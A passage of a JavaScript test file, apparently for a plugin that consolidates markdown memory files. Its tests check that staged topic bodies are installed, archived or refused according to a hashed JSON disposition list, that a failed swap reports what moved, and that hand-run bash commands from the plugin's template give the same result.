  writeFileSync(join(fx.dir, 'MEMORY.proposed.summary.md'), summaryText(fx.dir, sha, DATE));
  const rows = [
    { file: 'feedback-alpha.md', disposition: alphaAs, staged_sha256: sha256(Buffer.from(stagedBody('alpha'))) },
    { file: 'procedural-beta.md', disposition: 'placed', staged_sha256: sha256(Buffer.from(stagedBody('beta'))) },
    { file: 'procedural-gamma.md', disposition: 'placed' },
  ];
  if (list) writeFileSync(join(fx.dir, DISPOSITIONS_FILE), `${JSON.stringify({ inbox_sha256: sha, rows }, null, 2)}\n`);
  git(fx.dir, fx.env, ['add', '.']);
  git(fx.dir, fx.env, ['commit', '-q', '-m', 'fixture: staged edits and their proposal']);
  return { ...fx, sha, rows };
}

test('swap installs a staged body only for a placed row whose hash matches', async (t) => {
  for (const alphaAs of ['archived', 'dropped']) {
    const fx = stagedFixture(t, { alphaAs });
    const liveAlpha = readFileSync(join(fx.dir, 'feedback-alpha.md'));
    const r = await swap(fx, async () => true);
    assert.equal(r.code, 0, r.err);
    assert.deepEqual(r.steps, EXPECTED_STEPS, 'the same documented steps');
    const read = (f) => readFileSync(join(fx.dir, f), 'utf8');
    // placed and matched: installed, and the body it replaced kept under _archive/
    assert.equal(read('procedural-beta.md'), stagedBody('beta'));
    assert.equal(read(`_archive/procedural-beta.${DATE}.topic.md`), LIVE_BETA);
    // archived or dropped: the staged body is archived and the live body is unchanged
    assert.deepEqual(readFileSync(join(fx.dir, 'feedback-alpha.md')), liveAlpha, alphaAs);
    assert.equal(read(`_archive/feedback-alpha.${DATE}.staged.md`), stagedBody('alpha'), alphaAs);
    assert.deepEqual(readdirSync(join(fx.dir, '_staged')), [], 'nothing is left staged');
    // one commit names the six paths and the topic paths, and leaves nothing behind
    // (the summary is unchanged since the proposal's commit, so git lists it as no change)
    const committed = git(fx.dir, fx.env, ['show', '--no-renames', '--name-only', '--format=', 'HEAD']).trim().split('\n').sort();
    assert.deepEqual(committed, [...commitPaths(DATE).filter((f) => f !== 'MEMORY.proposed.summary.md'), 'procedural-beta.md', '_staged/procedural-beta.md', `_archive/procedural-beta.${DATE}.topic.md`,
      '_staged/feedback-alpha.md', `_archive/feedback-alpha.${DATE}.staged.md`].sort());
    // Only the proposal files' removal is left, as in every swap (they are not among the six paths).
    assert.equal(git(fx.dir, fx.env, ['status', '--porcelain=v1', '-uall']), ' D MEMORY.proposed.md\n D _archive/ARCHIVE.proposed.md\n');
    assert.match(r.out.join('\n'), /topic files moved: .*_staged\/procedural-beta\.md -> procedural-beta\.md/);
  }

  // A staged body changed after the proposal read it: refused, nothing changes. Also when it changes during the
  // confirmation, which the recheck under the inbox lock catches.
  for (const when of ['before', 'during']) {
    const fx = stagedFixture(t);
    const change = () => writeFileSync(join(fx.dir, '_staged/procedural-beta.md'), stagedBody('beta, again'));
    if (when === 'before') change();
    let before = when === 'before' ? snapshot(fx) : null;
    const r = await swap(fx, async () => { if (when === 'during') { change(); before = snapshot(fx); } return true; });
    assert.equal(r.code, 1, when);
    assert.match(r.err, /_staged\/procedural-beta\.md changed since the proposal/, when);
    assert.match(r.err, /nothing changed/, when);
    assert.deepEqual(r.steps, when === 'during' ? ['check-inbox-hash'] : [], when);
    assert.deepEqual(snapshot(fx), before, when);
  }

  // A staged body with no disposition, a disposition list missing while bodies are staged, a row the proposal
  // placed without linking it, and a list that does not parse: each refused with nothing changed.
  const refusals = [
    ['no disposition for a staged body', (fx) => writeFileSync(join(fx.dir, '_staged/procedural-gamma.md'), stagedBody('gamma')), /a staged body has no disposition: _staged\/procedural-gamma\.md|did not read the staged body _staged\/procedural-gamma\.md/],
    ['no disposition list', (fx) => rmSync(join(fx.dir, DISPOSITIONS_FILE)), /a staged body has no disposition: .*no MEMORY\.proposed\.dispositions\.json/],
    ['an inbox row left out', (fx) => rewriteList(fx, (doc) => { doc.rows = doc.rows.filter((r) => r.file !== 'procedural-gamma.md'); }), /no disposition for inbox row\(s\): procedural-gamma\.md/],
    ['a body the proposal did not read', (fx) => rewriteList(fx, (doc) => { delete doc.rows[1].staged_sha256; }), /did not read the staged body _staged\/procedural-beta\.md/],
    ['placed but not linked', (fx) => rewriteList(fx, (doc) => { doc.rows[0].disposition = 'placed'; doc.rows[0].file = 'feedback-alpha.md'; },
      (dir) => writeFileSync(join(dir, 'MEMORY.proposed.md'), [...INDEX_HEAD, '## Procedural', ROW_BETA, ROW_GAMMA, ''].join('\n'))), /feedback-alpha\.md is placed .* does not link it/],
    ['an unknown disposition', (fx) => rewriteList(fx, (doc) => { doc.rows[0].disposition = 'kept'; }), /disposition must be one of placed, archived, dropped/],
    ['an unknown key', (fx) => rewriteList(fx, (doc) => { doc.approved = true; }), /exactly "inbox_sha256" and "rows"/],
    ['another inbox snapshot', (fx) => rewriteList(fx, (doc) => { doc.inbox_sha256 = 'f'.repeat(64); }), /written for inbox f{64}, not the summary's snapshot/],
    ['not JSON', (fx) => writeFileSync(join(fx.dir, DISPOSITIONS_FILE), 'placed: procedural-beta.md\n'), /MEMORY\.proposed\.dispositions\.json: not JSON/],
  ];
  for (const [label, spoil, want] of refusals) {
    const fx = stagedFixture(t);
    spoil(fx);
    const before = snapshot(fx);
    const r = await swap(fx);
    assert.equal(r.code, 1, label);
    assert.match(r.err, want, `${label}: ${r.err}`);
    assert.deepEqual(snapshot(fx), before, label);
  }
});

function rewriteList(fx, edit, alsoDir) {
  const doc = JSON.parse(readFileSync(join(fx.dir, DISPOSITIONS_FILE), 'utf8'));
  edit(doc);
  writeFileSync(join(fx.dir, DISPOSITIONS_FILE), JSON.stringify(doc));
  if (alsoDir) alsoDir(fx.dir);
}

test('a swap that fails after a topic body moved exits 3, names what moved and keeps the replaced body', async (t) => {
  const fx = stagedFixture(t);
  // git cannot take its index lock, so git-add fails after every file has moved.
  const r = await swap(fx, async () => { writeFileSync(join(fx.dir, '.git/index.lock'), ''); return true; });
  rmSync(join(fx.dir, '.git/index.lock'));
  assert.equal(r.code, 3, r.err);
  assert.match(r.err, /step git-add failed/);
  assert.match(r.err, /topic files moved: procedural-beta\.md copied to _archive\/procedural-beta\.2026-10-05\.topic\.md; _staged\/feedback-alpha\.md -> _archive\/feedback-alpha\.2026-10-05\.staged\.md; _staged\/procedural-beta\.md -> procedural-beta\.md/);
  assert.match(r.err, /copied to _archive\/ first/);
  assert.equal(readFileSync(join(fx.dir, `_archive/procedural-beta.${DATE}.topic.md`), 'utf8'), LIVE_BETA, 'the replaced live body is kept');
});

test('the plan shown before the prompt names each staged move', async (t) => {
  const fx = stagedFixture(t);
  const pre = preflight({ dir: fx.dir, env: fx.env });
  assert.equal(pre.ok, true, pre.message);
  const shown = describePlan(pre.plan).join('\n');
  assert.match(shown, /install topic +_staged\/procedural-beta\.md -> procedural-beta\.md \(sha256 [0-9a-f]{64}\)/);
  assert.match(shown, /old body procedural-beta\.md -> _archive\/procedural-beta\.2026-10-05\.topic\.md/);
  assert.match(shown, /archive topic +_staged\/feedback-alpha\.md -> _archive\/feedback-alpha\.2026-10-05\.staged\.md \(archived; the live feedback-alpha\.md stays\)/);
});

test('the hand-run swap commands /memory-consolidate writes move the same files as the swap', async (t) => {
  const bySwap = stagedFixture(t), byHand = stagedFixture(t);
  const r = await swap(bySwap, async () => true);
  assert.equal(r.code, 0, r.err);
  // The command file's template, filled in as step 6 tells the model to: one line per staged body a `# each` names.
  const command = readFileSync(fileURLToPath(new URL('../plugin/commands/memory-consolidate.md', import.meta.url)), 'utf8');
  const template = command.match(/```bash\n([\s\S]*?)```/)[1];
  const topics = byHand.rows.filter((row) => row.staged_sha256).map((row) => ({ ...row, stem: row.file.replace(/\.md$/, '') }));
  const applies = (kind, topic) => (kind.startsWith('each archived or dropped') ? topic.disposition !== 'placed'
    : kind.startsWith('each placed') ? topic.disposition === 'placed' : kind.startsWith('each staged body'));
  const script = template.split('\n').flatMap((line) => {
    const each = line.match(/#\s*(each .*)$/);
    if (!each) return [line];
    const bare = line.replace(/\s+#\s*each .*$/, '');
    return topics.filter((topic) => applies(each[1], topic)).map((topic) => bare.replaceAll('<topic>', topic.stem).replaceAll('<staged sha256>', topic.staged_sha256));
  }).join('\n').replaceAll('<memory dir>', byHand.dir).replaceAll('<snapshot sha256>', byHand.sha).replaceAll('<YYYY-MM-DD>', DATE);
  assert.doesNotMatch(script, /<[a-zA-Z -]+>/, 'every placeholder is filled');
  execFileSync('bash', ['-c', script], { env: byHand.env, stdio: 'pipe' });
  const files = (fx) => Object.fromEntries(Object.entries(snapshot(fx).files).filter(([f]) => f !== 'MEMORY.proposed.summary.md'));
  assert.deepEqual(files(byHand), files(bySwap), 'the same files, byte for byte');
  const committed = (fx) => git(fx.dir, fx.env, ['show', '--no-renames', '--name-only', '--format=', 'HEAD']).trim().split('\n').sort();
  assert.deepEqual(committed(byHand), committed(bySwap), 'the same paths committed');
  assert.equal(snapshot(byHand).status, snapshot(bySwap).status);
});
